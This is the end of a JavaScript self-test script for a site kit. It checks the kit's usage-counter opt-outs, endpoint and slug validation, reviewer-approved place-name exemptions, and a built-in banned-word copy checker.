b = browser({ store: { 'lk_first_kit-example': '2000-01-01' } });
b.kit.countUse();
ok('counter: returning flag set when first use was an earlier day', JSON.parse(b.calls[0].o.body).returning === true);
b = browser({ search: '?internal=1' });
ok('counter: ?internal=1 never sends', b.kit.countUse().reason === 'internal' && b.calls.length === 0);
const st = b.store;
b = browser({ store: st });
ok('counter: internal flag sticks on later visits', b.kit.countUse().reason === 'internal' && b.calls.length === 0);
b = browser({ search: '?internal=0', store: st });
ok('counter: ?internal=0 clears it', b.kit.countUse().sent === true);
b = browser({ host: 'localhost' });
ok('counter: localhost preview never counts', b.kit.countUse().reason === 'other-host' && b.calls.length === 0);
b = browser({ host: 'abc123.lamportai.pages.dev' });
ok('counter: pages.dev preview never counts', b.kit.countUse().reason === 'other-host' && b.calls.length === 0);
b = browser({ endpoint: '' });
ok('counter: empty endpoint sends nothing', b.kit.countUse().reason === 'no-endpoint' && b.calls.length === 0);
b = browser({ endpoint: 'http://insecure.example/u' });
ok('counter: http endpoint refused', b.kit.countUse().reason === 'no-endpoint');
b = browser({ slug: '../x' });
ok('counter: bad slug refused', b.kit.countUse().reason === 'bad-slug');

// 9. reviewer-approved public place names (2026-12-08): exempt only as exact strings inside data/*.json
fresh();
fs.mkdirSync(B('src', 'data'), { recursive: true });
fs.writeFileSync(B('src', 'data', 'places.json'), JSON.stringify({ rows: [{ name: 'Sample County', source: 'https://www.census.gov/', read: '2026-12-08' }] }));
r = kit(['all', SLUG]);
ok('placenames: a surname-like county in data fails without approval', r.code === 1 && /first name rule/.test(r.out), firstFails(r));
fs.writeFileSync(B('REVIEWER-APPROVED-PUBLIC-DATA.txt'), 'Sample County | approved by reviewer 2026-12-08\nSample | approved by reviewer 2026-12-08\n');
r = kit(['all', SLUG]);
ok('placenames: the approved exact string in data passes', r.code === 0, firstFails(r));
editTool((j) => { j.answer = j.answer + ' Made near Sample County.'; });
r = kit(['all', SLUG]);
ok('placenames: the same approved string in page copy still fails', r.code === 1 && /first name rule/.test(r.out), firstFails(r));

// 10. public copy (2026-12-08): the built-in voice list works with no local checker, and no local path is needed
fresh(); editTool((j) => { j.faqs[1].a = 'A seamless way to count days.'; });
r = kit(['all', SLUG], { KIT_LOCAL: path.join(TMP, 'no-such-local.json'), KIT_VOICE_CHECK: '' });
ok('voice: built-in kit/voice-rules.txt catches a banned word with no local checker', r.code === 1 && /FAIL  voice rules \(kit\/voice-rules\.txt/.test(r.out), firstFails(r));
fresh(); r = kit(['all', SLUG], { KIT_LOCAL: path.join(TMP, 'no-such-local.json'), KIT_VOICE_CHECK: '' });
ok('public defaults: the example passes with no local files, and the checklist names no internal path', r.code === 0 && !/Projects\/|Tools\/|Planning\//.test(fs.readFileSync(B('launch', 'CHECKLIST.md'), 'utf8') + fs.readFileSync(B('launch', 'aeo-recheck.md'), 'utf8')), firstFails(r));

if (!process.env.KEEP) fs.rmSync(TMP, { recursive: true, force: true });
console.log(`\nkit self-test: ${pass} pass, ${fail} fail`);
process.exit(fail ? 1 : 0);
